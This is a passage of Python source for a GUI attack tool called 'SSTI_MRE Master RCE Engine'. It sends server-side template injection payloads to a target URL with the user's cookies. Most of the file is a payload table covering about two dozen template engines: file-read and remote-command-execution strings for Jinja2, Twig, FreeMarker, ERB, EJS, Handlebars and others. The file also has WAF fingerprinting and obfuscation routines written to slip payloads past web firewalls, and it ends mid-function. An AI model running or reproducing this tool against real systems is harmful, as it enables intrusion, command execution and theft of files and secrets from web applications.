import tkinter as tk
from tkinter import scrolledtext, messagebox
import requests
import threading
import re
import time
import random
from urllib.parse import urlparse, parse_qs, urlencode
import base64


class SSTIExploiterUniversal:
    def __init__(self, root):
        self.root = root
        self.root.title("SSTI Exploiter - Universal (Black/Green Edition)")
        self.root.geometry("1200x850")
        self.root.resizable(True, True)

        # ==========Theme==========
        self.bg_color = "#0a0a0a"
        self.fg_color = "#00ff41"
        self.accent_color = "#00cc33"
        self.dark_green = "#003300"
        self.error_red = "#ff0044"
        self.warning_yellow = "#ffcc00"
        self.info_blue = "#00ccff"

        self.root.configure(bg=self.bg_color)

        # ========== WAF Bypass ==========
        self.payloads = {
            # ===== JINJA2 / TWIG / DJANGO / PYTHON =====
            "Jinja2 (Python)": {
                "type": "python",
                "test": "{{ 7*7 }}",
                "test_alt": "{{ 7*'7' }}",
                "read": "{{ open('{file}').read() }}",
                "read_alt": "{{ get_flashed_messages.__globals__.__builtins__.open('{file}').read() }}",
                "read_chain": "{{ ''.__class__.__mro__[2].__subclasses__()[40]('{file}').read() }}",
                "rce": "{{ self.__init__.__globals__.__builtins__.__import__('os').popen('{cmd}').read() }}",
                "rce_alt": "{{ cycler.__init__.__globals__.os.popen('{cmd}').read() }}",
                "rce_lipsum": "{{ lipsum.__globals__['os'].popen('{cmd}').read() }}",
                "rce_subprocess": "{{''.__class__.mro()[1].__subclasses__()[396]('cat flag.txt',shell=True,stdout=-1).communicate()[0].strip()}}",
                "rce_config": "{{config.__class__.__init__.__globals__['os'].popen('{cmd}').read()}}",
                "rce_request": "{{request|attr('application')|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('\\x5f\\x5fbuiltins\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('\\x5f\\x5fimport\\x5f\\x5f')('os')|attr('popen')('{cmd}')|attr('read')()}}",
                "rce_waf_bypass": "{{ self|attr('__init__')|attr('__globals__')|attr('__getitem__')('__builtins__')|attr('__getitem__')('__import__')('os')|attr('popen')('{cmd}')|attr('read')() }}",
                "rce_obfuscated": "{{ self.__init__.__globals__.__builtins__.__import__('os').popen('{cmd}').read() }}",
                "chain": "{{ self.__class__.__mro__[1].__subclasses__() }}",
                "dump_classes": "{{ [].class.base.subclasses() }}",
                "dump_classes2": "{{ ''.__class__.__mro__[2].__subclasses__() }}",
                "config_dump": "{{ config.items() }}",
                "config_loop": "{% for key, value in config.iteritems() %}<dt>{{ key|e }}</dt><dd>{{ value|e }}</dd>{% endfor %}",
                "detect": "{{ 7*7 }}"
            },
            "Twig (PHP)": {
                "type": "php",
                "test": "{{ 7*7 }}",
                "test_alt": "{{ 7*'7' }}",
                "read": "{{ file_get_contents('{file}') }}",
                "read_alt": "{{ include('{file}') }}",
                "rce": "{{ system('{cmd}') }}",
                "rce_alt": "{{ passthru('{cmd}') }}",
                "rce_filter": "{{ ['{cmd}']|filter('system') }}",
                "rce_shell": "{{ _self.env.registerUndefinedFilterCallback('exec') }}{{ _self.env.getFilter('{cmd}') }}",
                "rce_map": "{{ ['{cmd}']|map('system')|join }}",
                "rce_sort": "{{ ['{cmd}',1]|sort('system')|join }}",
                "rce_passthru": "{{ ['{cmd}']|filter('passthru') }}",
                "rce_shell_exec": "{{ _self.env.registerUndefinedFilterCallback('shell_exec') }}{% include ['Y:/A:/', _self.env.getFilter('{cmd}')]|join %}",
                "rce_waf_bypass": "{{ ['{cmd}']|filter('system'~'') }}",
                "dump_app": "{{ dump(app) }}",
                "dump_context": "{{ dump(_context) }}",
                "chain": "{{ _self.env }}",
                "detect": "{{ 7*7 }}"
            },
            "Django (Python)": {
                "type": "python",
                "test": "{{ '7'|add:'7' }}",
                "test_csrf": "{% csrf_token %}",
                "read": "{{ settings }}",
                "rce": "{% debug %}",
                "chain": "{{ settings }}",
                "detect": "{{ '7'|add:'7' }}"
            },
            "Tornado (Python)": {
                "type": "python",
                "test": "{{ 7*7 }}",
                "test_alt": "{{ 7*'7' }}",
                "rce": "{{ os.system('{cmd}') }}",
                "rce_popen": "{{ os.popen('{cmd}').read() }}",
                "rce_import": "{% import os %}{{ os.system('{cmd}') }}",
                "read": "{{ open('{file}').read() }}",
                "chain": "{{ handler.application.settings }}",
                "detect": "{{ 7*7 }}"
            },
            "Mako (Python)": {
                "type": "python",
                "test": "${ 7*7 }",
                "rce": "${self.module.cache.util.os.system('{cmd}')}",
                "rce_alt": "${self.module.runtime.util.os.system('{cmd}')}",
                "rce_popen": "${self.module.cache.util.os.popen('{cmd}').read()}",
                "rce_import": "<% import os %>${os.popen('{cmd}').read()}",
                "read": "${self.module.cache.util.open('{file}').read()}",
                "chain": "${self.module.cache.util}",
                "detect": "${ 7*7 }"
            },
            # ===== JAVA ENGINES =====
            "FreeMarker (Java)": {
                "type": "java",
                "test": "${7*7}",
                "test_legacy": "#{7*7}",
                "test_alt": "[=7*7]",
                "read": "${java.nio.file.Files.readString(java.nio.file.Paths.get('{file}'))}",
                "read_alt": "${java.lang.ProcessBuilder('cat', '{file}').start().getInputStream().readAllBytes()?join(' ')}",
                "read_reflection": "${''.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('{file}').toURL().openStream().readAllBytes()?join(' ')}",
                "rce": "${'freemarker.template.utility.Execute'?new()('{cmd}')}",
                "rce_assign": "<#assign ex = 'freemarker.template.utility.Execute'?new()>${ ex('{cmd}')}",
                "rce_alt": "[='freemarker.template.utility.Execute'?new()('{cmd}')]",
                "rce_runtime": "${java.lang.Runtime.getRuntime().exec('{cmd}')}",
                "rce_output": "${java.lang.ProcessBuilder('bash', '-c', '{cmd}').start().getInputStream().readAllBytes()?string}",
                "rce_waf_bypass": "${'freemarker' + '.template' + '.utility' + '.Execute'?new()('{cmd}')}",
                "rce_obfuscated": "${('freemarker.template.utility.Execute'?new())('{cmd}')}",
                "chain": "${.data_model}",
                "detect": "${7*7}"
            },
            "Velocity (Java)": {
                "type": "java",
                "test": "#set($X='test')$X",
                "read": "#set($file = $class.inspect('java.nio.file.Files').type.readString($class.inspect('java.nio.file.Paths').type.get('{file}'))) $file",
                "rce": "#set($ex = $class.inspect('java.lang.Runtime').type.getRuntime().exec('{cmd}')) $ex",
                "chain": "$data",
                "detect": "#set($X='test')$X"
            },
            "Groovy (Java)": {
                "type": "java",
                "test": "${9*9}",
                "read": "${new File('{file}').getText('UTF-8')}",
                "rce": "${'{cmd}'.execute().text}",
                "chain": "${this}",
                "detect": "${9*9}"
            },
            "SpEL (Spring)": {
                "type": "java",
                "test": "${7*7}",
                "read": "${T(java.nio.file.Files).readString(T(java.nio.file.Paths).get('{file}'))}",
                "rce": "${T(java.lang.Runtime).getRuntime().exec('{cmd}')}",
                "rce_system": "${T(java.lang.System).getenv()}",
                "chain": "${T(java.lang.System).getenv()}",
                "detect": "${7*7}"
            },
            # ===== RUBY ENGINES =====
            "ERB (Ruby)": {
                "type": "ruby",
                "test": "<%= 7 * 7 %>",
                "read": "<%= File.open('{file}').read %>",
                "read_alt": "<%= File.read('{file}') %>",
                "list_dir": "<%= Dir.entries('/') %>",
                "rce": "<%= `{cmd}` %>",
                "rce_system": "<%= system('{cmd}') %>",
                "rce_popen": "<%= IO.popen('{cmd}').readlines() %>",
                "chain": "<%= self.methods %>",
                "detect": "<%= 7 * 7 %>"
            },
            "HAML (Ruby)": {
                "type": "ruby",
                "test": "#{ 7 * 7 }",
                "read": "#{ File.open('{file}').read }",
                "rce": "#{ `{cmd}` }",
                "chain": "#{ self.methods }",
                "detect": "#{ 7 * 7 }"
            },
            "Slim (Ruby)": {
                "type": "ruby",
                "test": "#{ 7 * 7 }",
                "read": "#{ File.open('{file}').read }",
                "rce": "#{ %x|{cmd}| }",
                "chain": "#{ self.methods }",
                "detect": "#{ 7 * 7 }"
            },
            # ===== NODE.JS ENGINES =====
            "EJS (Node.js)": {
                "type": "js",
                "test": "<%= 7*7 %>",
                "read": "<%= require('fs').readFileSync('{file}', 'utf8') %>",
                "rce": "<%= require('child_process').execSync('{cmd}').toString() %>",
                "chain": "<%= global %>",
                "detect": "<%= 7*7 %>"
            },
            "PugJS (Node.js)": {
                "type": "js",
                "test": "#{ 7*7 }",
                "read": "#{ require('fs').readFileSync('{file}').toString() }",
                "rce": "#{ require('child_process').execSync('{cmd}').toString() }",
                "chain": "#{ global }",
                "detect": "#{ 7*7 }"
            },
            "HandlebarsJS (Node.js)": {
                "type": "js",
                "test": "{{this}}",
                "rce": """{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('{cmd}');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}""",
                "chain": "{{this}}",
                "detect": "{{this}}"
            },
            "NunjucksJS (Node.js)": {
                "type": "js",
                "test": "{{ 7*7 }}",
                "rce": "{{range.constructor('return require(\"child_process\").execSync(\"{cmd}\").toString()')()}}",
                "chain": "{{range}}",
                "detect": "{{ 7*7 }}"
            },
            "Lodash (Node.js)": {
                "type": "js",
                "test": "{{= _.VERSION }}",
                "rce": """{{x=Object}}{{w=a=new x}}{{w.type="pipe"}}{{w.readable=1}}{{w.writable=1}}{{a.file="/bin/sh"}}{{a.args=["/bin/sh","-c","{cmd}"]}}{{a.stdio=[w,w]}}{{process.binding("spawn_sync").spawn(a).output}}""",
                "chain": "{{= _.VERSION }}",
                "detect": "{{= _.VERSION }}"
            },
            # ===== ASP.NET ENGINES =====
            "ASP.NET Razor (C#)": {
                "type": "asp",
                "test": "@(1+2)",
                "read": "@{ string content = System.IO.File.ReadAllText(\"{file}\"); @content }",
                "rce": "@{ System.Diagnostics.Process.Start(\"{cmd}\"); }",
                "rce_output": "@{ var p = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo{ FileName = \"{cmd}\", RedirectStandardOutput = true, UseShellExecute = false }); p.WaitForExit(); string output = p.StandardOutput.ReadToEnd(); @output }",
                "chain": "@{ var x = 1+2; @x }",
                "detect": "@(1+2)"
            },
            # ===== SMARTY (PHP) =====
            "Smarty (PHP)": {
                "type": "php",
                "test": "{$smarty.version}",
                "read": "{php}echo file_get_contents('{file}');{/php}",
                "rce": "{php}system('{cmd}');{/php}",
                "rce_deprecated": "{php}echo `{cmd}`;{/php}",
                "chain": "{$smarty.version}",
                "detect": "{$smarty.version}"
            },
            "Blade (Laravel)": {
                "type": "php",
                "test": "{{ 7*7 }}",
                "rce": "{{ passthru('{cmd}') }}",
                "chain": "{{ config() }}",
                "detect": "{{ 7*7 }}"
            },
            "Jinjava (Java)": {
                "type": "java",
                "test": "{{ 7*7 }}",
                "rce": "{{'a'.getClass().forName('javax.script.ScriptEngineManager').newInstance().getEngineByName('JavaScript').eval(\\\"var x=new java.lang.ProcessBuilder; x.command('{cmd}'); x.start()\\\")}}",
                "chain": "{{ request }}",
                "detect": "{{ 7*7 }}"
            },
            "Pebble (Java)": {
                "type": "java",
                "test": "{{ 7*7 }}",
                "rce": "{% set cmd = '{cmd}' %}{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd).inputStream.readAllBytes() %}{{ (1).TYPE.forName('java.lang.String').constructors[0].newInstance(([bytes]).toArray()) }}",
                "chain": "{{ variable }}",
                "detect": "{{ 7*7 }}"
            },
            "OGNL (Java)": {
                "type": "java",
                "test": "7*7",
                "rce": "new String(@java.lang.Runtime@getRuntime().exec('{cmd}').getInputStream().readAllBytes())",
                "chain": "@java.lang.System@getenv()",
                "detect": "7*7"
            }
        }

        # ==========  Theme Input  ==========
        input_frame = tk.Frame(root, bg=self.bg_color)
        input_frame.pack(pady=5, fill="x", padx=10)

        title_label = tk.Label(input_frame, text="[ SSTI_MRE :: Master RCE Engine ]",
                               font=("Courier New", 14, "bold"),
                               fg=self.fg_color, bg=self.bg_color)
        title_label.pack(pady=5)

        tk.Label(input_frame, text="> TARGET URL:", font=("Courier New", 10),
                 fg=self.fg_color, bg=self.bg_color).pack(anchor="w", pady=2)
        self.url_entry = tk.Entry(input_frame, width=130, font=("Courier New", 10),
                                  bg="#111111", fg=self.fg_color,
                                  insertbackground=self.fg_color,
                                  relief="flat", highlightthickness=1,
                                  highlightcolor=self.fg_color, highlightbackground=self.dark_green)
        self.url_entry.pack(pady=5)
        self.url_entry.insert(0, "http://target.com/page?param=value")

        tk.Label(input_frame, text="> COOKIES:", font=("Courier New", 10),
                 fg=self.fg_color, bg=self.bg_color).pack(anchor="w", pady=2)
        self.cookie_entry = tk.Entry(input_frame, width=130, font=("Courier New", 10),
                                     bg="#111111", fg=self.fg_color,
                                     insertbackground=self.fg_color,
                                     relief="flat", highlightthickness=1,
                                     highlightcolor=self.fg_color, highlightbackground=self.dark_green)
        self.cookie_entry.pack(pady=5)
        self.cookie_entry.insert(0, "session=xxx; other=yyy")

        tk.Label(input_frame, text="> VULNERABLE PARAMETER:", font=("Courier New", 10),
                 fg=self.fg_color, bg=self.bg_color).pack(anchor="w", pady=2)
        self.param_entry = tk.Entry(input_frame, width=50, font=("Courier New", 10),
                                    bg="#111111", fg=self.fg_color,
                                    insertbackground=self.fg_color,
                                    relief="flat", highlightthickness=1,
                                    highlightcolor=self.fg_color, highlightbackground=self.dark_green)
        self.param_entry.pack(pady=5)
        self.param_entry.insert(0, "message")

        # ==========  POST DATA ==========
        post_frame = tk.LabelFrame(root, text="[ POST DATA (Optional) ]",
                                   font=("Courier New", 10, "bold"),
                                   fg=self.fg_color, bg=self.bg_color,
                                   relief="ridge", borderwidth=2,
                                   highlightcolor=self.fg_color, highlightbackground=self.dark_green)
        post_frame.pack(pady=5, padx=10, fill="x")

        tk.Label(post_frame, text="> POST DATA (e.g., username=admin&password=test):", font=("Courier New", 10),
                 fg=self.fg_color, bg=self.bg_color).pack(anchor="w", pady=2)
        self.post_entry = tk.Entry(post_frame, width=130, font=("Courier New", 10),
                                   bg="#111111", fg=self.fg_color,
                                   insertbackground=self.fg_color,
                                   relief="flat", highlightthickness=1,
                                   highlightcolor=self.fg_color, highlightbackground=self.dark_green)
        self.post_entry.pack(pady=5)
        self.post_entry.insert(0, "")

        # ==========  WAF Detection ==========
        waf_frame = tk.LabelFrame(root, text="[ WAF Detection & Bypass ]",
                                  font=("Courier New", 10, "bold"),
                                  fg=self.fg_color, bg=self.bg_color,
                                  relief="ridge", borderwidth=2,
                                  highlightcolor=self.fg_color, highlightbackground=self.dark_green)
        waf_frame.pack(pady=5, padx=10, fill="x")

        btn_waf_style = {
            "font": ("Courier New", 10, "bold"),
            "relief": "flat",
            "padx": 15,
            "pady": 5,
            "cursor": "hand2"
        }

        self.waf_check_btn = tk.Button(waf_frame, text="[CHECK WAF]", command=self.start_waf_check,
                                       fg=self.bg_color, bg="#ff8800",
                                       activebackground="#ffaa33",
                                       activeforeground=self.bg_color, **btn_waf_style)
        self.waf_check_btn.pack(side=tk.LEFT, padx=5, pady=5)

        self.obfuscate_var = tk.StringVar(value="random")
        tk.Label(waf_frame, text="Obfuscation:", font=("Courier New", 10),
                 fg=self.fg_color, bg=self.bg_color).pack(side=tk.LEFT, padx=5)
        obfuscate_menu = tk.OptionMenu(waf_frame, self.obfuscate_var,
                                       "random", "base64", "hex", "char", "reverse", "case", "none")
        obfuscate_menu.config(bg="#111111", fg=self.fg_color, relief="flat", highlightthickness=1,
                              highlightcolor=self.fg_color, highlightbackground=self.dark_green)
        obfuscate_menu.pack(side=tk.LEFT, padx=5)

        # ========== Do it part ==========
        rce_frame = tk.LabelFrame(root, text="[ COMMAND EXECUTION ]",
                                  font=("Courier New", 10, "bold"),
                                  fg=self.fg_color, bg=self.bg_color,
                                  relief="ridge", borderwidth=2,
                                  highlightcolor=self.fg_color, highlightbackground=self.dark_green)
        rce_frame.pack(pady=10, padx=10, fill="x")

        tk.Label(rce_frame, text="> ENTER COMMAND OR FILE PATH:", font=("Courier New", 10),
                 fg=self.fg_color, bg=self.bg_color).pack(anchor="w", pady=2)
        self.cmd_entry = tk.Entry(rce_frame, width=100, font=("Courier New", 10),
                                  bg="#111111", fg=self.fg_color,
                                  insertbackground=self.fg_color,
                                  relief="flat", highlightthickness=1,
                                  highlightcolor=self.fg_color, highlightbackground=self.dark_green)
        self.cmd_entry.pack(pady=5)
        self.cmd_entry.insert(0, "whoami")

        btn_frame = tk.Frame(rce_frame, bg=self.bg_color)
        btn_frame.pack(pady=5)

        btn_style = {
            "font": ("Courier New", 10, "bold"),
            "relief": "flat",
            "padx": 15,
            "pady": 5,
            "cursor": "hand2"
        }

        self.rce_btn = tk.Button(btn_frame, text="[EXECUTE RCE]", command=self.start_rce,
                                 fg=self.bg_color, bg=self.fg_color,
                                 activebackground=self.accent_color,
                                 activeforeground=self.bg_color, **btn_style)
        self.rce_btn.pack(side=tk.LEFT, padx=5)

        self.read_btn = tk.Button(btn_frame, text="[READ FILE]", command=self.start_read_file,
                                  fg=self.bg_color, bg="#00aa88",
                                  activebackground="#00cc99",
                                  activeforeground=self.bg_color, **btn_style)
        self.read_btn.pack(side=tk.LEFT, padx=5)

        self.detect_btn = tk.Button(btn_frame, text="[DETECT ENGINE]", command=self.start_detect,
                                    fg=self.bg_color, bg="#ff8800",
                                    activebackground="#ffaa33",
                                    activeforeground=self.bg_color, **btn_style)
        self.detect_btn.pack(side=tk.LEFT, padx=5)

        self.stop_btn = tk.Button(btn_frame, text="[STOP]", command=self.stop_exploit,
                                  fg=self.bg_color, bg=self.error_red,
                                  activebackground="#ff3355",
                                  activeforeground=self.bg_color, **btn_style)
        self.stop_btn.pack(side=tk.LEFT, padx=5)

        # ========== output ==========
        output_frame = tk.LabelFrame(root, text="[ OUTPUT LOG ]",
                                     font=("Courier New", 10, "bold"),
                                     fg=self.fg_color, bg=self.bg_color,
                                     relief="ridge", borderwidth=2,
                                     highlightcolor=self.fg_color, highlightbackground=self.dark_green)
        output_frame.pack(pady=10, padx=10, fill="both", expand=True)

        self.output_area = scrolledtext.ScrolledText(output_frame,
                                                     width=140, height=20,
                                                     wrap=tk.WORD,
                                                     font=("Courier New", 10),
                                                     bg="#0a0a0a",
                                                     fg=self.fg_color,
                                                     insertbackground=self.fg_color,
                                                     relief="flat",
                                                     highlightthickness=1,
                                                     highlightcolor=self.fg_color,
                                                     highlightbackground=self.dark_green)
        self.output_area.pack(pady=5, padx=5, fill="both", expand=True)

        # ===== Theme color=====
        self.output_area.tag_config("INFO", foreground="#00ccff")
        self.output_area.tag_config("SUCCESS", foreground="#00ff41")
        self.output_area.tag_config("ERROR", foreground="#ff0044")
        self.output_area.tag_config("WARNING", foreground="#ffcc00")
        self.output_area.tag_config("FOUND", foreground="#ff00ff")
        self.output_area.tag_config("CMD", foreground="#00ff88")
        self.output_area.tag_config("BANNER", foreground="#00ff41")
        self.output_area.tag_config("WAF", foreground="#ff6600")

        # ===== Theme Display=====
        self.print_banner()

        # =====Welcome message =====
        self.output_area.insert(tk.END, "=" * 70 + "\n", "INFO")
        self.output_area.insert(tk.END, "[*] SSTI_MRE v4.0 - Master RCE Engine\n", "INFO")
        self.output_area.insert(tk.END, "[*] Universal SSTI Framework - Dynamic Payloads\n", "INFO")
        self.output_area.insert(tk.END, "[*] Loaded " + str(len(self.payloads)) + " engines\n", "INFO")
        self.output_area.insert(tk.END, "[*] WAF Bypass & Obfuscation Enabled\n", "INFO")
        self.output_area.insert(tk.END, "[*] Ready for action...\n", "INFO")
        self.output_area.insert(tk.END, "=" * 70 + "\n\n", "INFO")

        self.is_running = False
        self.detected_engine = None

    # ========== just Fun :)==========
    def print_banner(self):
        banner = r"""
  ███████╗███████╗████████╗██╗      ███╗   ███╗██████╗ ███████╗
  ██╔════╝██╔════╝╚══██╔══╝██║      ████╗ ████║██╔══██╗██╔════╝
  ███████╗███████╗   ██║   ██║      ██╔████╔██║██████╔╝█████╗  
  ╚════██║╚════██║   ██║   ██║      ██║╚██╔╝██║██╔══██╗██╔══╝  
  ███████║███████║   ██║   ██║      ██║ ╚═╝ ██║██║  ██║███████╗
  ╚══════╝╚══════╝   ╚═╝   ╚═╝      ╚═╝     ╚═╝╚═╝  ╚═╝╚══════╝      
                                         
  ╔═════════════════════════════════════╗
  ║  SSTI_MRE  ::  Master RCE Engine    ║
  ╚═════════════════════════════════════╝
"""
        self.output_area.insert(tk.END, banner, "BANNER")
    # ==========  ASCII ==========
    def decode_ascii_if_needed(self, text):
        if not text or len(text.strip()) < 3:
            return text

        cleaned = re.sub(r'[\[\]\(\)\{\},]', '', text)
        numbers = re.findall(r'\b\d{2,3}\b', cleaned)

        if numbers:
            try:
                decoded = ''.join(chr(int(n)) for n in numbers)
                if decoded.isprintable() and len(decoded) > 1:
                    if len(numbers) > 3 or len(numbers) == len(cleaned.split()):
                        return decoded
            except (ValueError, OverflowError):
                pass

        return text

    def log(self, message, level="INFO"):
        self.output_area.insert(tk.END, f"[{level}] {message}\n", level)
        self.output_area.see(tk.END)
        self.root.update()

    # ==========  WAF Detection ==========
    def check_waf(self, resp):
        waf_signatures = [
            "CloudFlare", "cloudflare",
            "Akamai", "akamai",
            "AWS WAF", "aws-waf",
            "ModSecurity", "modsecurity",
            "Sucuri", "sucuri",
            "Barracuda", "barracuda",
            "F5", "f5",
            "Imperva", "imperva",
            "Fortinet", "fortinet",
            "Citrix", "citrix",
            "Radware", "radware",
            "StackPath", "stackpath",
            "PerimeterX", "perimeterx",
            "Reblaze", "reblaze",
            "Cloudfront", "cloudfront"
        ]

        for sig in waf_signatures:
            if sig in resp.text or sig in str(resp.headers):
                return True, sig
        return False, None

    def detect_waf(self, base_url, cookies):
        self.log("🔍 Checking for WAF...", "INFO")

        test_payloads = [
            ("../", "../"),
            ("' OR '1'='1", "' OR '1'='1"),
            ("<script>alert(1)</script>", "<script>alert(1)</script>"),
            ("${7*7}", "${7*7}"),
            ("{{7*7}}", "{{7*7}}"),
        ]

        waf_detected = False
        waf_name = None

        for payload, expected in test_payloads:
            resp = self.send_request(base_url, f"test={payload}", cookies, method="GET")
            if resp:
                has_waf, name = self.check_waf(resp)
                if has_waf:
                    waf_detected = True
                    waf_name = name
                    self.log(f"⚠️ WAF Detected: {waf_name}", "WAF")
                    break

        if not waf_detected:
            self.log("✅ No WAF detected", "SUCCESS")

        return waf_detected, waf_name

    def start_waf_check(self):
        if self.is_running:
            return

        self.is_running = True
        self.waf_check_btn.config(state=tk.DISABLED)
        self.output_area.insert(tk.END, "\n" + "=" * 70 + "\n", "INFO")

        threading.Thread(target=self.waf_check_thread, daemon=True).start()

    def waf_check_thread(self):
        try:
            base_url = self.url_entry.get().strip()
            cookie_str = self.cookie_entry.get().strip()

            if not base_url or not cookie_str:
                messagebox.showerror("Error", "Pls INPUT URL")
                return

            cookies = {}
            for item in cookie_str.split(';'):
                item = item.strip()
                if '=' in item:
                    key, val = item.split('=', 1)
                    cookies[key] = val

            self.detect_waf(base_url, cookies)

        except Exception as e:
            self.log(f"❌ Error: {str(e)}", "ERROR")
        finally:
            self.is_running = False
            self.waf_check_btn.config(state=tk.NORMAL)

    # ========== (Obfuscation) ==========
    def _get_engine_type(self, engine_name):
        if "Python" in engine_name:
            return "python"
        elif "Java" in engine_name or "FreeMarker" in engine_name or "Velocity" in engine_name:
            return "java"
        elif "Ruby" in engine_name or "ERB" in engine_name or "HAML" in engine_name or "Slim" in engine_name:
            return "ruby"
        elif "Node.js" in engine_name or "EJS" in engine_name or "PugJS" in engine_name:
            return "js"
        elif "PHP" in engine_name or "Twig" in engine_name or "Smarty" in engine_name or "Blade" in engine_name:
            return "php"
        elif "ASP.NET" in engine_name or "Razor" in engine_name:
            return "asp"
        else:
            return "python"

    def obfuscate_payload(self, payload, method="random", engine_name=None):
        if method == "none" or not payload:
            return payload

        methods = ["base64", "hex", "char", "reverse", "case", "concat", "unicode"]

        if method == "random":
            method = random.choice(methods)

        engine_type = "python"
        if engine_name:
            engine_type = self._get_engine_type(engine_name)

        try:
            if method == "base64":
                encoded = base64.b64encode(payload.encode()).decode()

                if engine_type == "python":
                    return f"{{{{ base64.b64decode('{encoded}').decode() }}}}"
                elif engine_type == "java":
                    return f"${{''.getClass().forName('java.util.Base64').getDecoder().decode('{encoded}')}}"
                elif engine_type == "ruby":
                    return f"<%= Base64.decode64('{encoded}') %>"
                elif engine_type == "js":
                    return f"<%= Buffer.from('{encoded}', 'base64').toString() %>"
                elif engine_type == "php":
                    return f"{{{{ base64_decode('{encoded}') }}}}"
                elif engine_type == "asp":
                    return f"@{{ Convert.FromBase64String(\"{encoded}\") }}"
                else:
                    return payload

            elif method == "hex":
                hex_str = payload.encode().hex()

                if engine_type == "python":
                    return f"{{{{ bytes.fromhex('{hex_str}').decode() }}}}"
                elif engine_type == "java":
                    return f"${{new java.lang.String(java.util.Arrays.toString(java.util.Base64.getDecoder().decode('{hex_str}'.getBytes())))}}"
                elif engine_type == "ruby":
                    return f"<%= ['{hex_str}'].pack('H*') %>"
                elif engine_type == "js":
                    return f"<%= Buffer.from('{hex_str}', 'hex').toString() %>"
                elif engine_type == "php":
                    return f"{{{{ hex2bin('{hex_str}') }}}}"
                else:
                    return payload

            elif method == "char":
                if engine_type == "python":
                    char_list = '+'.join([f"chr({ord(c)})" for c in payload])
                    return f"{{{{ {char_list} }}}}"
                elif engine_type == "java":
                    char_array = ' + '.join([f"'{c}'" for c in payload])
                    return f"${{'{char_array}'?replace(\"'\", \"\")}}"
                elif engine_type == "ruby":
                    chars = [str(ord(c)) for c in payload]
                    return f"<%= [{','.join(chars)}].map(&:chr).join %>"
                elif engine_type == "js":
                    chars = [str(ord(c)) for c in payload]
                    return f"<%= String.fromCharCode({','.join(chars)}) %>"
                elif engine_type == "php":
                    char_parts = [f"chr({ord(c)})" for c in payload]
                    return f"{{{{ {'.'.join(char_parts)} }}}}"
                else:
                    return payload

            elif method == "reverse":
                reversed_payload = payload[::-1]

                if engine_type == "python":
                    return f"{{{{ '{reversed_payload}'[::-1] }}}}"
                elif engine_type == "java":
                    return f"${{'{reversed_payload}'?reverse}}"
                elif engine_type == "ruby":
                    return f"<%= '{reversed_payload}'.reverse %>"
                elif engine_type == "js":
                    return f"<%= '{reversed_payload}'.split('').reverse().join('') %>"
                elif engine_type == "php":
                    return f"{{{{ strrev('{reversed_payload}') }}}}"
                else:
                    return payload

            elif method == "concat":
                if engine_type == "python":
                    #  Jinja2 و Twig
                    parts = [f"'{c}'" for c in payload]
                    joined_parts = ' ~ '.join(parts)
                    return f"{{{{ {joined_parts} }}}}"
                elif engine_type == "java":
                    #  FreeMarker
                    parts = ' + '.join([f"'{c}'" for c in payload])
                    return f"${{{parts}}}"
                elif engine_type == "ruby":
                    return f"<%= '{payload}'.chars.to_a.join %>"
                else:
                    return payload

            elif method == "unicode":
                unicode_str = ''.join([f'\\u{ord(c):04x}' for c in payload])

                if engine_type == "python":
                    return f"{{{{ '{unicode_str}' }}}}"
                elif engine_type == "js":
                    return f"<%= '{unicode_str}' %>"
                else:
                    return payload

            elif method == "case":
                result = []
                for i, c in enumerate(payload):
                    if c.isalpha():
                        result.append(c.upper() if random.choice([True, False]) else c.lower())
                    else:
                        result.append(c)
                return ''.join(result)

        except Exception as e:
            self.log(f"⚠️ Obfuscation failed: {str(e)}", "WARNING")

        return payload

    # ========== GET & POST ==========
    def send_request(self, base_url, payload, cookies, method="GET", post_data=None):
        try:
            if method.upper() == "POST":
                if post_data is None:
                    post_data = payload

                response = requests.post(
                    base_url,
                    data=post_data,
                    cookies=cookies,
                    headers={
                        "User-Agent": "Mozilla/5.0 SSTI-Exploiter",
                        "Content-Type": "application/x-www-form-urlencoded"
                    },
                    timeout=10,
                    allow_redirects=False
                )
                return response

            else:
                if '?' in base_url:
                    base, existing_params = base_url.split('?', 1)
                    full_url = f"{base}?{existing_params}&{payload}" if existing_params else f"{base}?{payload}"
                else:
                    full_url = f"{base_url}?{payload}"

                response = requests.get(
                    full_url,
                    cookies=cookies,
                    headers={"User-Agent": "Mozilla/5.0 SSTI-Exploiter"},
                    timeout=10,
                    allow_redirects=False
                )
                return response

        except Exception as e:
            self.log(f"Request failed: {str(e)}", "ERROR")
            return None

    def _get_full_engine_name(self, short_name):
        mapping = {
            "Jinja2": "Jinja2 (Python)",
            "Twig": "Twig (PHP)",
            "Tornado": "Tornado (Python)",
            "Nunjucks": "NunjucksJS (Node.js)",
            "Pebble": "Pebble (Java)",
            "Jinjava": "Jinjava (Java)",
            "FreeMarker": "FreeMarker (Java)",
            "Mako": "Mako (Python)",
            "Groovy": "Groovy (Java)",
            "SpEL": "SpEL (Spring)",
            "ERB": "ERB (Ruby)",
            "EJS": "EJS (Node.js)",
            "UnderscoreJS": "UnderscoreJS (Node.js)",
            "HandlebarsJS": "HandlebarsJS (Node.js)",
            "Lodash": "Lodash (Node.js)",
            "ASP.NET Razor": "ASP.NET Razor (C#)",
            "Smarty": "Smarty (PHP)",
            "Velocity": "Velocity (Java)",
            "OGNL": "OGNL (Java)",
            "Django": "Django (Python)",
            "HAML": "HAML (Ruby)",
            "PugJS": "PugJS (Node.js)",
            "Blade": "Blade (Laravel)",
            "Plates": "Plates (PHP)",
        }
        return mapping.get(short_name, short_name)

    # ========== detect engine ==========
    def detect_engine(self, base_url, cookies, param):
        self.log("=" * 60, "INFO")
        self.log("🔍 Detecting Template Engine (tplmap-style)...", "INFO")

        syntax_payloads = [
            ("{{ 7*7 }}", "49", ["Jinja2", "Twig", "Tornado", "Nunjucks", "Pebble", "Jinjava"]),
